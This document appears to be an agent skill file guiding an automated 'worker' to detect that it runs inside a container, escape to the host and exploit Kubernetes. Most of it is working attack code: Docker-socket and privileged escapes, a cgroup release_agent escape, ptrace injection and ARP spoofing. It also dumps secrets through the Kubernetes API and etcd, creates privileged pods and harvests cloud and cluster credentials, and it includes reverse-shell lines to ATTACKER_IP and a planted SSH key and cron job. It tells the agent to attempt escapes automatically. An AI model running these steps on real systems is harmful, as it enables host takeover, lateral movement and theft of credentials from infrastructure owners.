---
name: container-escape
description: >
  Container and Kubernetes security assessment skill. Covers container detection,
  capability enumeration, escape techniques (Docker socket, privileged, cgroup,
  capabilities), Kubernetes RBAC abuse, and post-escape actions.
metadata:
  type: skill
  tags:
    - container
    - docker
    - kubernetes
    - escape
    - privilege-escalation
    - lateral-movement
  mitre_attack:
    - T1611 - Escape to Host
    - T1610 - Deploy Container
    - T1613 - Container and Resource Discovery
    - T1552.007 - Container API
    - T1078.001 - Default Accounts (K8s service accounts)
---

# Container Escape & Kubernetes Exploitation

## Overview

When the worker detects it is operating inside a container, this skill guides systematic
container assessment, escape attempts, and Kubernetes exploitation. The worker should
automatically detect containerization and attempt escape when the engagement scope permits.

## 1. Container Detection

Run these checks first to determine if you are in a container and what kind:

```bash
# Primary detection
echo "=== Container Detection ==="
[ -f /.dockerenv ] && echo "DOCKER: /.dockerenv exists"
[ -f /run/.containerenv ] && echo "PODMAN: /run/.containerenv exists"
grep -q "docker\|kubepods\|containerd" /proc/1/cgroup 2>/dev/null && echo "CGROUP: Container cgroup detected"
grep -q "docker\|overlay" /proc/self/mountinfo 2>/dev/null && echo "MOUNT: Container filesystem detected"

# Check process namespace
if [ "$(cat /proc/1/sched 2>/dev/null | head -1 | awk '{print $1}')" != "systemd" ] && \
   [ "$(cat /proc/1/sched 2>/dev/null | head -1 | awk '{print $1}')" != "init" ]; then
  echo "PID1: Not systemd/init — likely container"
fi

# Hostname pattern (containers often have random short hostnames)
hostname
cat /etc/hostname 2>/dev/null

# Limited device access
ls /dev/ | wc -l  # Containers typically have very few devices

# Check if running in Kubernetes
[ -f /var/run/secrets/kubernetes.io/serviceaccount/token ] && echo "KUBERNETES: Service account token found"
[ -n "$KUBERNETES_SERVICE_HOST" ] && echo "KUBERNETES: K8s env vars present ($KUBERNETES_SERVICE_HOST)"
```

## 2. Information Gathering

### Capabilities and Security Context

```bash
echo "=== Capabilities ==="
# Current capabilities
cat /proc/self/status | grep -i cap
capsh --print 2>/dev/null

# Decode capability hex to names
CAP_HEX=$(cat /proc/self/status | grep CapEff | awk '{print $2}')
echo "Effective capabilities hex: $CAP_HEX"
capsh --decode=$CAP_HEX 2>/dev/null

# Check specific dangerous capabilities
# CAP_SYS_ADMIN (0x200000) = cgroup escape, mount
# CAP_SYS_PTRACE (0x80000) = process injection
# CAP_NET_ADMIN (0x1000) = network manipulation
# CAP_DAC_READ_SEARCH (0x4) = read any file
# CAP_NET_RAW (0x2000) = raw sockets
python3 -c "
caps = int('$CAP_HEX', 16)
dangerous = {
    0: 'CAP_CHOWN', 1: 'CAP_DAC_OVERRIDE', 2: 'CAP_DAC_READ_SEARCH',
    5: 'CAP_KILL', 6: 'CAP_SETGID', 7: 'CAP_SETUID',
    8: 'CAP_SETPCAP', 12: 'CAP_NET_ADMIN', 13: 'CAP_NET_RAW',
    16: 'CAP_SYS_MODULE', 17: 'CAP_SYS_RAWIO', 18: 'CAP_SYS_CHROOT',
    19: 'CAP_SYS_PTRACE', 21: 'CAP_SYS_ADMIN', 22: 'CAP_SYS_BOOT',
    23: 'CAP_SYS_NICE', 24: 'CAP_SYS_RESOURCE', 25: 'CAP_SYS_TIME',
    38: 'CAP_PERFMON', 39: 'CAP_BPF'
}
print('Dangerous capabilities:')
for bit, name in dangerous.items():
    if caps & (1 << bit):
        print(f'  [!] {name}')
" 2>/dev/null

# AppArmor / SELinux
cat /proc/self/attr/current 2>/dev/null
cat /proc/self/attr/apparmor/current 2>/dev/null
getenforce 2>/dev/null

# Seccomp
grep Seccomp /proc/self/status
```

### Filesystem and Mounts

```bash
echo "=== Mounts and Volumes ==="
mount | grep -v "proc\|sys\|cgroup"
cat /proc/self/mountinfo | grep -v "proc\|sys\|cgroup"

# Host filesystem mounted?
mount | grep -E "/ type (ext4|xfs|btrfs)" | grep -v "overlay"
findmnt -t ext4,xfs,btrfs 2>/dev/null

# Docker socket mounted?
ls -la /var/run/docker.sock 2>/dev/null
ls -la /run/docker.sock 2>/dev/null
find / -name "docker.sock" 2>/dev/null

# Sensitive host paths
ls -la /host 2>/dev/null
ls -la /hostfs 2>/dev/null
ls -la /rootfs 2>/dev/null

# Check writable paths outside container
mount | grep "rw," | grep -v "overlay\|tmpfs\|proc\|sys"
```

### Environment and Network

```bash
echo "=== Environment ==="
env | sort

echo "=== Network Position ==="
ip addr 2>/dev/null || ifconfig 2>/dev/null
ip route 2>/dev/null || route -n 2>/dev/null
cat /etc/resolv.conf
cat /etc/hosts

# Check for other containers on the network
ip neigh 2>/dev/null
arp -a 2>/dev/null

# Scan common container/service ports nearby
for port in 22 80 443 2375 2376 3306 5432 5985 6379 8080 8443 9200 10250 10255 27017; do
  (echo >/dev/tcp/172.17.0.1/$port) 2>/dev/null && echo "Host 172.17.0.1:$port OPEN"
done
```

## 3. Escape Techniques

### 3.1 Docker Socket Mount

The most reliable escape. If `/var/run/docker.sock` is mounted, you have full control of the Docker daemon on the host.

```bash
# Check for Docker socket
if [ -S /var/run/docker.sock ]; then
  echo "[!] Docker socket is mounted — full escape possible"

  # Method 1: Run a privileged container that mounts the host filesystem
  docker -H unix:///var/run/docker.sock run -d --name escape \
    -v /:/host --privileged --pid=host --net=host \
    alpine:latest sleep 86400

  docker -H unix:///var/run/docker.sock exec -it escape chroot /host bash

  # Method 2: If docker binary not available, use curl
  # List containers
  curl -s --unix-socket /var/run/docker.sock http://localhost/containers/json | python3 -m json.tool

  # Create privileged container via API
  curl -s --unix-socket /var/run/docker.sock -X POST \
    -H "Content-Type: application/json" \
    http://localhost/containers/create?name=escape \
    -d '{"Image":"alpine:latest","Cmd":["sleep","86400"],"HostConfig":{"Binds":["/:/host"],"Privileged":true,"PidMode":"host","NetworkMode":"host"}}'

  # Start it
  curl -s --unix-socket /var/run/docker.sock -X POST http://localhost/containers/escape/start

  # Execute command on host
  # Create exec
  EXEC_ID=$(curl -s --unix-socket /var/run/docker.sock -X POST \
    -H "Content-Type: application/json" \
    http://localhost/containers/escape/exec \
    -d '{"AttachStdout":true,"AttachStderr":true,"Cmd":["chroot","/host","bash","-c","id && cat /etc/shadow | head -5"]}' | python3 -c "import sys,json; print(json.load(sys.stdin)['Id'])")

  # Start exec
  curl -s --unix-socket /var/run/docker.sock -X POST \
    -H "Content-Type: application/json" \
    http://localhost/exec/$EXEC_ID/start \
    -d '{"Detach":false,"Tty":false}'
fi
```

### 3.2 Privileged Container Escape

If the container is running with `--privileged`, you have access to all host devices and can use `nsenter`.

```bash
# Check if privileged
if [ "$(cat /proc/self/status | grep CapEff | awk '{print $2}')" = "000001ffffffffff" ] || \
   capsh --print 2>/dev/null | grep -q "cap_sys_admin"; then
  echo "[!] Privileged container — escape via nsenter"

  # Method 1: nsenter into host PID 1 namespace
  nsenter --target 1 --mount --uts --ipc --net --pid -- bash

  # Method 2: Mount host filesystem via block device
  fdisk -l 2>/dev/null
  DISK=$(fdisk -l 2>/dev/null | grep "Linux filesystem" | head -1 | awk '{print $1}')
  if [ -n "$DISK" ]; then
    mkdir -p /mnt/host
    mount $DISK /mnt/host
    echo "[+] Host filesystem mounted at /mnt/host"
    ls /mnt/host/
    chroot /mnt/host bash
  fi

  # Method 3: Load kernel module
  # Create a simple reverse shell kernel module or use modprobe
  insmod /path/to/module.ko 2>/dev/null
fi
```

### 3.3 CAP_SYS_ADMIN + cgroup Escape (notify_on_release)

Classic container escape using cgroup release_agent:

```bash
if capsh --print 2>/dev/null | grep -q "cap_sys_admin" || \
   [ "$(cat /proc/self/status | grep CapEff | awk '{print $2}')" = "000001ffffffffff" ]; then

  echo "[!] CAP_SYS_ADMIN — cgroup escape"

  # Find a writable cgroup
  d=$(dirname $(ls -x /s*/fs/c*/*/r* 2>/dev/null | head -1))
  if [ -z "$d" ]; then
    # Create our own cgroup
    mkdir -p /tmp/cgrp
    mount -t cgroup -o rdma cgroup /tmp/cgrp 2>/dev/null || mount -t cgroup -o memory cgroup /tmp/cgrp 2>/dev/null
    d=/tmp/cgrp
  fi

  mkdir -p $d/escape
  echo 1 > $d/escape/notify_on_release

  # Get the host path of our container's filesystem
  host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)

  # Set the release_agent to execute our command on the host
  echo "$host_path/cmd" > $d/release_agent

  # Create the command to execute on the host
  cat > /cmd << 'HOSTCMD'
#!/bin/bash
id > /tmp/escape_proof
cat /etc/hostname >> /tmp/escape_proof
# Add reverse shell or other payload here:
# bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1
HOSTCMD
  chmod +x /cmd

  # Trigger the escape by creating and exiting a process in the cgroup
  sh -c "echo \$\$ > $d/escape/cgroup.procs"

  # Wait and check
  sleep 1
  cat /tmp/escape_proof 2>/dev/null && echo "[+] ESCAPED TO HOST"
fi
```

### 3.4 CAP_SYS_PTRACE — Process Injection

Inject into a host process visible from the container:

```bash
if capsh --print 2>/dev/null | grep -q "cap_sys_ptrace"; then
  echo "[!] CAP_SYS_PTRACE — process injection possible"

  # Find host processes (requires shared PID namespace)
  ps aux | grep -v "grep\|ps\|sleep" | head -20

  # Inject shellcode into a host process using python
  python3 << 'INJECT'
import ctypes, ctypes.util, struct, os

PTRACE_ATTACH = 16
PTRACE_DETACH = 17
PTRACE_POKETEXT = 4
PTRACE_GETREGS = 12
PTRACE_SETREGS = 13
PTRACE_CONT = 7

libc = ctypes.CDLL(ctypes.util.find_library("c"), use_errno=True)

# Target a host process (e.g., PID 1 child)
target_pid = 1  # Adjust to actual host process

if libc.ptrace(PTRACE_ATTACH, target_pid, 0, 0) == 0:
    print(f"[+] Attached to PID {target_pid}")
    os.waitpid(target_pid, 0)
    libc.ptrace(PTRACE_DETACH, target_pid, 0, 0)
    print("[+] Process injection capability confirmed")
else:
    print("[-] Cannot attach — PID namespace not shared or permission denied")
INJECT
fi
```

### 3.5 CAP_NET_ADMIN — Network Manipulation

```bash
if capsh --print 2>/dev/null | grep -q "cap_net_admin"; then
  echo "[!] CAP_NET_ADMIN — network attacks possible"

  # ARP spoofing to intercept traffic
  # Install tools
  apt-get update -qq && apt-get install -y -qq dsniff arpspoof ettercap-text-only 2>/dev/null || \
  pip install scapy 2>/dev/null

  # Discover hosts
  ip neigh
  arp -a

  # ARP spoof the gateway
  GATEWAY=$(ip route | grep default | awk '{print $3}')
  echo "Gateway: $GATEWAY"
  # arpspoof -i eth0 -t <target_ip> $GATEWAY &
  # arpspoof -i eth0 -t $GATEWAY <target_ip> &

  # Network namespace escape (if available)
  ls /proc/1/ns/net 2>/dev/null && nsenter --net=/proc/1/ns/net ip addr
fi
```

### 3.6 Writable hostPath Volumes

```bash
# Check for host paths mounted writable
echo "=== Writable Host Paths ==="
mount | grep -E "type (ext4|xfs|btrfs|nfs)" | grep "rw,"

# If /etc from host is mounted
if mount | grep -q "/etc.*rw"; then
  echo "[!] Host /etc is writable"
  # Add SSH key
  mkdir -p /host-etc/../root/.ssh 2>/dev/null
  echo "ssh-rsa AAAA...your_key... attacker@pwned" >> /host-etc/../root/.ssh/authorized_keys
  # Add cron job
  echo "* * * * * root bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1" >> /host-etc/crontab
fi

# If host's /var/run is mounted (systemd socket access)
if [ -S /host-var-run/docker.sock ] || [ -S /host/var/run/docker.sock ]; then
  echo "[!] Host docker socket accessible via mount"
fi
```

### 3.7 CVE-Based Escapes

```bash
echo "=== Checking for known CVEs ==="

# Get kernel version
uname -r
# Get runc version
runc --version 2>/dev/null
docker --version 2>/dev/null

# CVE-2024-21626 (runc < 1.1.12) — leaked fd to host filesystem
# Check if /proc/self/fd contains host references
ls -la /proc/self/fd/ 2>/dev/null | grep -v "pipe\|socket\|anon"

# CVE-2022-0492 — cgroup escape via unshare
unshare -Urm sh -c 'mount -t cgroup -o rdma cgroup /mnt 2>/dev/null && echo "CVE-2022-0492 VULNERABLE"'

# CVE-2022-0185 — integer overflow in legacy_parse_param
# Requires CAP_SYS_ADMIN in user namespace
uname -r | grep -E "5\.(1[0-6]|[0-9])\." && echo "Kernel may be vulnerable to CVE-2022-0185"

# DirtyPipe (CVE-2022-0847) — kernel >= 5.8, < 5.16.11
KVER=$(uname -r | sed 's/-.*//;s/\./ /g')
KMAJOR=$(echo $KVER | awk '{print $1}')
KMINOR=$(echo $KVER | awk '{print $2}')
KPATCH=$(echo $KVER | awk '{print $3}')
if [ "$KMAJOR" = "5" ] && [ "$KMINOR" -ge 8 ] && [ "$KMINOR" -le 16 ]; then
  echo "[!] Kernel $KMAJOR.$KMINOR.$KPATCH may be vulnerable to DirtyPipe (CVE-2022-0847)"
fi
```

## 4. Kubernetes Exploitation

### Service Account Token

```bash
echo "=== Kubernetes Assessment ==="
SA_TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null)
SA_CA=$(cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt 2>/dev/null)
SA_NS=$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace 2>/dev/null)
K8S_API="https://$KUBERNETES_SERVICE_HOST:$KUBERNETES_SERVICE_PORT"

if [ -n "$SA_TOKEN" ]; then
  echo "Namespace: $SA_NS"
  echo "API Server: $K8S_API"

  # What can I do?
  # Using kubectl if available
  kubectl auth can-i --list 2>/dev/null

  # Or using curl
  curl -sk -H "Authorization: Bearer $SA_TOKEN" "$K8S_API/apis/authorization.k8s.io/v1/selfsubjectrulesreviews" \
    -X POST -H "Content-Type: application/json" \
    -d "{\"apiVersion\":\"authorization.k8s.io/v1\",\"kind\":\"SelfSubjectRulesReview\",\"spec\":{\"namespace\":\"$SA_NS\"}}" 2>/dev/null | python3 -m json.tool

  # List pods
  curl -sk -H "Authorization: Bearer $SA_TOKEN" "$K8S_API/api/v1/namespaces/$SA_NS/pods" 2>/dev/null | python3 -c "
import sys, json
pods = json.load(sys.stdin)
for pod in pods.get('items', []):
    name = pod['metadata']['name']
    status = pod['status']['phase']
    sa = pod['spec'].get('serviceAccountName', 'default')
    print(f'{name} ({status}) sa={sa}')
"

  # List secrets
  curl -sk -H "Authorization: Bearer $SA_TOKEN" "$K8S_API/api/v1/namespaces/$SA_NS/secrets" 2>/dev/null | python3 -c "
import sys, json, base64
secrets = json.load(sys.stdin)
for s in secrets.get('items', []):
    name = s['metadata']['name']
    stype = s.get('type', 'unknown')
    print(f'{name} ({stype})')
    if stype == 'kubernetes.io/service-account-token':
        token = base64.b64decode(s['data']['token']).decode()
        print(f'  Token: {token[:50]}...')
"

  # List all namespaces
  curl -sk -H "Authorization: Bearer $SA_TOKEN" "$K8S_API/api/v1/namespaces" 2>/dev/null | python3 -c "
import sys, json
ns = json.load(sys.stdin)
for n in ns.get('items', []):
    print(n['metadata']['name'])
"
fi
```

### RBAC Abuse — Privileged Pod Creation

```bash
# Check if we can create pods
kubectl auth can-i create pods 2>/dev/null
# Or via curl
curl -sk -H "Authorization: Bearer $SA_TOKEN" "$K8S_API/apis/authorization.k8s.io/v1/selfsubjectaccessreviews" \
  -X POST -H "Content-Type: application/json" \
  -d '{"apiVersion":"authorization.k8s.io/v1","kind":"SelfSubjectAccessReview","spec":{"resourceAttributes":{"namespace":"'"$SA_NS"'","verb":"create","resource":"pods"}}}' 2>/dev/null

# Create a privileged pod that mounts the host
cat << 'PRIVPOD' | kubectl apply -f - 2>/dev/null
apiVersion: v1
kind: Pod
metadata:
  name: node-escape
  namespace: default
spec:
  hostPID: true
  hostNetwork: true
  containers:
  - name: escape
    image: alpine:latest
    command: ["nsenter", "--target", "1", "--mount", "--uts", "--ipc", "--net", "--pid", "--", "bash"]
    securityContext:
      privileged: true
    volumeMounts:
    - name: host-root
      mountPath: /host
  volumes:
  - name: host-root
    hostPath:
      path: /
      type: Directory
PRIVPOD

# Or via curl
curl -sk -H "Authorization: Bearer $SA_TOKEN" -X POST \
  -H "Content-Type: application/json" \
  "$K8S_API/api/v1/namespaces/$SA_NS/pods" \
  -d '{"apiVersion":"v1","kind":"Pod","metadata":{"name":"node-escape"},"spec":{"hostPID":true,"hostNetwork":true,"containers":[{"name":"escape","image":"alpine:latest","command":["sleep","86400"],"securityContext":{"privileged":true},"volumeMounts":[{"name":"host","mountPath":"/host"}]}],"volumes":[{"name":"host","hostPath":{"path":"/"}}]}}'
```

### etcd Access

```bash
# Check if etcd is reachable (usually port 2379)
(echo >/dev/tcp/127.0.0.1/2379) 2>/dev/null && echo "etcd reachable on localhost"

# From the K8s API server node
ETCDCTL_API=3 etcdctl --endpoints=https://127.0.0.1:2379 \
  --cacert=/etc/kubernetes/pki/etcd/ca.crt \
  --cert=/etc/kubernetes/pki/etcd/server.crt \
  --key=/etc/kubernetes/pki/etcd/server.key \
  get / --prefix --keys-only 2>/dev/null | head -30

# Dump all secrets from etcd
ETCDCTL_API=3 etcdctl --endpoints=https://127.0.0.1:2379 \
  --cacert=/etc/kubernetes/pki/etcd/ca.crt \
  --cert=/etc/kubernetes/pki/etcd/server.crt \
  --key=/etc/kubernetes/pki/etcd/server.key \
  get /registry/secrets --prefix 2>/dev/null
```

### Kubelet API (Port 10250)

```bash
# Check kubelet on each node
for ip in $(kubectl get nodes -o jsonpath='{.items[*].status.addresses[?(@.type=="InternalIP")].address}' 2>/dev/null); do
  echo "=== Node: $ip ==="
  # Unauthenticated kubelet API
  curl -sk "https://$ip:10250/pods" 2>/dev/null | python3 -c "
import sys, json
try:
    pods = json.load(sys.stdin)
    for p in pods.get('items', []):
        print(f\"  {p['metadata']['namespace']}/{p['metadata']['name']}\")
except: pass
"
  # Execute command on a pod via kubelet
  # curl -sk "https://$ip:10250/run/<namespace>/<pod>/<container>" -X POST -d "cmd=id"

  # Read-only kubelet (10255, often unauthenticated)
  curl -s "http://$ip:10255/pods" 2>/dev/null | python3 -m json.tool | head -20
done
```

### Helm Tiller (Legacy) and Dashboard

```bash
# Check for Tiller (Helm v2)
kubectl get pods --all-namespaces | grep tiller 2>/dev/null
curl -s http://tiller-deploy.kube-system:44134 2>/dev/null

# Check for Kubernetes Dashboard without auth
for ip in $(kubectl get svc --all-namespaces | grep dashboard | awk '{print $4}'); do
  curl -sk "https://$ip" 2>/dev/null | head -5
done
kubectl get svc --all-namespaces | grep -i dashboard
```

## 5. Post-Escape Actions

Once you have escaped to the host:

```bash
echo "=== Post-Escape Enumeration ==="

# Confirm you are on the host
hostname
id
cat /etc/os-release
uname -a

# Get all Docker/container credentials
docker inspect $(docker ps -q) 2>/dev/null | python3 -c "
import sys, json
containers = json.load(sys.stdin)
for c in containers:
    name = c['Name']
    envs = c.get('Config', {}).get('Env', [])
    secrets = [e for e in envs if any(k in e.lower() for k in ['pass', 'secret', 'key', 'token', 'api'])]
    if secrets:
        print(f'{name}:')
        for s in secrets:
            print(f'  {s}')
"

# Enumerate other containers
docker ps -a
docker network ls
docker volume ls

# Check for Kubernetes control plane components
ls /etc/kubernetes/pki/ 2>/dev/null
cat /etc/kubernetes/admin.conf 2>/dev/null
cat /root/.kube/config 2>/dev/null

# Cloud credentials on the host
cat /root/.aws/credentials 2>/dev/null
cat /root/.azure/accessTokens.json 2>/dev/null
cat /root/.config/gcloud/application_default_credentials.json 2>/dev/null

# Network discovery from host perspective
ip addr
ip route
iptables -L -n 2>/dev/null
ss -tlnp
```

## 6. Decision Tree

```
In a container?
├── Docker socket mounted? (/var/run/docker.sock)
│   └── YES → Section 3.1 (highest reliability escape)
├── Privileged container? (all caps)
│   └── YES → Section 3.2 (nsenter or mount host disk)
├── CAP_SYS_ADMIN?
│   └── YES → Section 3.3 (cgroup notify_on_release)
├── CAP_SYS_PTRACE + shared PID namespace?
│   └── YES → Section 3.4 (process injection)
├── CAP_NET_ADMIN?
│   └── YES → Section 3.5 (ARP spoof, network manipulation)
├── Writable host path mounted?
│   └── YES → Section 3.6 (write SSH key, cron, etc.)
├── Vulnerable kernel/runc version?
│   └── YES → Section 3.7 (CVE exploits)
├── Kubernetes service account token?
│   ├── Can create pods? → Section 4 (privileged pod)
│   ├── Can read secrets? → Dump all secrets
│   ├── Can exec into pods? → Lateral to other pods
│   └── Limited? → Enumerate what you can access
└── None of the above
    ├── Check for misconfigurations in /proc /sys
    ├── Scan internal network for services
    └── Report container is hardened
```
